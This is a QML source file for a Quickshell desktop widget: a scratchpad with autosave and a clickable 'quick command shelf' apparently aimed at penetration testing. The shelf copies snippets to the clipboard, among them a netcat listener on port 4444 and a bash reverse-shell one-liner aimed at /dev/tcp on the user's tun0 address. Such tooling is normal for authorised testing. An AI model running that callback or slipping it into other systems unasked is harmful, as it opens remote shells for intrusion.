pragma ComponentBehavior: Bound

import QtQuick
import QtQuick.Controls
import QtQuick.Layouts
import Quickshell
import Quickshell.Io
import Caelestia.Config
import qs.components
import qs.services

StyledRect {
    id: root

    property bool active: false
    property string tun0: ""
    property bool loaded: false
    property bool dirty: false
    property int editRevision: 0
    property int savingRevision: -1
    property bool clearArmed: false
    property string copiedLabel: ""

    readonly property string scratchPath:
        Quickshell.env("HOME") + "/.local/share/quickshell/scratchpad.md"

    function forceEditorFocus(): void {
        editor.forceActiveFocus();
        editor.cursorPosition = editor.length;
    }

    function flushSave(): void {
        saveTimer.stop();
        if (loaded && dirty) {
            savingRevision = editRevision;
            scratchFile.setText(editor.text);
        }
    }

    function clearNotes(): void {
        editor.text = "";
        clearArmed = false;
        clearTimer.stop();
    }

    function copySnippet(label: string, value: string): void {
        Quickshell.execDetached(["wl-copy", value]);
        copiedLabel = label;
        copiedTimer.restart();
    }

    color: Colours.palette.m3surfaceContainer
    radius: Tokens.rounding.large
    border.width: 1
    border.color: Colours.palette.m3outlineVariant

    implicitHeight: content.implicitHeight + Tokens.padding.large * 2

    onActiveChanged: {
        if (!active) {
            clearTimer.stop();
            copiedTimer.stop();
            if (dirty)
                flushSave();
        }
    }

    Process {
        id: initializeScratchpad

        Component.onCompleted: exec([
            "python3",
            Quickshell.shellPath("utils/controlcenter.py"),
            "init-scratchpad"
        ])

        stdout: StdioCollector {
            onStreamFinished: scratchFile.reload()
        }
    }

    FileView {
        id: scratchFile

        path: root.scratchPath
        atomicWrites: true
        blockWrites: false

        onLoaded: {
            if (!root.loaded) {
                editor.text = text();
                root.loaded = true;
                root.dirty = false;
                if (root.active)
                    Qt.callLater(() => root.forceEditorFocus());
            }
        }

        onSaved: {
            if (root.savingRevision === root.editRevision)
                root.dirty = false;
        }

        onSaveFailed: error => {
            root.dirty = true;
            console.warn("Scratchpad save failed:", error);
        }
    }

    Timer {
        id: saveTimer

        interval: 450
        repeat: false
        onTriggered: root.flushSave()
    }

    Timer {
        id: clearTimer

        interval: 2200
        repeat: false
        onTriggered: root.clearArmed = false
    }

    Timer {
        id: copiedTimer

        interval: 1000
        repeat: false
        onTriggered: root.copiedLabel = ""
    }

    ColumnLayout {
        id: content

        anchors.fill: parent
        anchors.margins: Tokens.padding.large
        spacing: Tokens.spacing.medium

        RowLayout {
            Layout.fillWidth: true

            StyledText {
                text: "03 / PERSISTENT SCRATCHPAD"
                font: Tokens.font.body.builders.medium.weight(Font.Medium).build()
                color: Colours.palette.m3onSurface
            }

            Item {
                Layout.fillWidth: true
            }

            StyledText {
                text: root.loaded ? "AUTOSAVE READY" : "LOADING"
                font: Tokens.font.body.small
                color: root.loaded ? Colours.palette.m3success : Colours.palette.m3onSurfaceVariant
            }
        }

        ScrollView {
            id: editorScroll

            Layout.fillWidth: true
            Layout.preferredHeight: 220
            clip: true

            TextArea {
                id: editor

                width: editorScroll.availableWidth
                implicitHeight: Math.max(205, contentHeight + Tokens.padding.large * 2)
                enabled: root.loaded

                color: Colours.palette.m3onSurface
                selectionColor: Colours.palette.m3primary
                selectedTextColor: Colours.palette.m3onPrimary
                placeholderText: "Write notes, commands, findings...\n\n# Assessment\n- Target:\n- Credentials:\n- Findings:\n"
                placeholderTextColor: Colours.palette.m3onSurfaceVariant

                font.family: "monospace"
                font.pixelSize: 12
                wrapMode: TextEdit.Wrap
                selectByMouse: true
                background: null

                onTextChanged: {
                    if (root.loaded) {
                        root.editRevision++;
                        root.dirty = true;
                        if (root.active)
                            saveTimer.restart();
                    }
                }
            }
        }

        RowLayout {
            Layout.fillWidth: true

            StyledText {
                text: editor.text.length + " CHAR  /  "
                    + (editor.text.length === 0 ? 0 : editor.text.split("\n").length)
                    + " LINES"
                font: Tokens.font.body.small
                color: Colours.palette.m3onSurfaceVariant
            }

            Item {
                Layout.fillWidth: true
            }

            StyledRect {
                implicitWidth: clearText.implicitWidth + Tokens.padding.medium * 2
                implicitHeight: clearText.implicitHeight + Tokens.padding.small * 2
                radius: Tokens.rounding.full
                color: root.clearArmed
                    ? Colours.palette.m3errorContainer
                    : Colours.palette.m3surfaceContainerHigh

                StateLayer {
                    color: root.clearArmed
                        ? Colours.palette.m3onErrorContainer
                        : Colours.palette.m3onSurface

                    onClicked: {
                        if (!root.clearArmed) {
                            root.clearArmed = true;
                            clearTimer.restart();
                        } else {
                            root.clearNotes();
                        }
                    }
                }

                StyledText {
                    id: clearText

                    anchors.centerIn: parent
                    text: root.clearArmed ? "CONFIRM CLEAR" : "CLEAR"
                    font: Tokens.font.body.small
                    color: root.clearArmed
                        ? Colours.palette.m3onErrorContainer
                        : Colours.palette.m3onSurface
                }
            }
        }

        StyledRect {
            Layout.fillWidth: true
            implicitHeight: 1
            color: Colours.palette.m3outlineVariant
        }

        StyledText {
            text: "QUICK COMMAND SHELF"
            font: Tokens.font.body.builders.medium.weight(Font.Medium).build()
            color: Colours.palette.m3onSurface
        }

        Flow {
            Layout.fillWidth: true
            spacing: Tokens.spacing.small

            Repeater {
                model: [
                    {
                        label: "PY HTTP",
                        command: "python3 -m http.server 8000"
                    },
                    {
                        label: "OFFLINE BWRAP",
                        command: "bwrap --unshare-net --die-with-parent --ro-bind /usr /usr --ro-bind /etc /etc --symlink usr/bin /bin --symlink usr/lib /lib --symlink usr/lib /lib64 --proc /proc --dev /dev --tmpfs /tmp --chdir /tmp /usr/bin/bash"
                    },
                    {
                        label: "NC LISTENER",
                        command: "rlwrap nc -lvnp 4444"
                    },
                    {
                        label: "TUN0 EXPORT",
                        command: "export TUN0=\"" + root.tun0 + "\""
                    },
                    {
                        label: "BASH CALLBACK",
                        command: "bash -c 'bash -i >& /dev/tcp/" + root.tun0 + "/4444 0>&1'"
                    },
                    {
                        label: "PODMAN PS",
                        command: "podman ps -a"
                    }
                ]

                delegate: StyledRect {
                    id: snippetChip

                    required property var modelData
                    readonly property bool available:
                        (modelData.label !== "TUN0 EXPORT" && modelData.label !== "BASH CALLBACK")
                        || root.tun0.length > 0

                    implicitWidth: chipText.implicitWidth + Tokens.padding.medium * 2
                    implicitHeight: chipText.implicitHeight + Tokens.padding.small * 2
                    radius: Tokens.rounding.full
                    color: Colours.palette.m3surfaceContainerHigh
                    opacity: available ? 1 : 0.45

                    StateLayer {
                        color: Colours.palette.m3onSurface
                        disabled: !snippetChip.available
                        onClicked: root.copySnippet(modelData.label, modelData.command)
                    }

                    StyledText {
                        id: chipText

                        anchors.centerIn: parent
                        text: root.copiedLabel === modelData.label
                            ? "COPIED"
                            : modelData.label
                        font: Tokens.font.body.small
                        color: root.copiedLabel === modelData.label
                            ? Colours.palette.m3primary
                            : Colours.palette.m3onSurface
                    }
                }
            }
        }

        StyledText {
            text: "SAVED TO ~/.local/share/quickshell/scratchpad.md"
            font: Tokens.font.body.small
            color: Colours.palette.m3onSurfaceVariant
            wrapMode: Text.Wrap
        }
    }
}
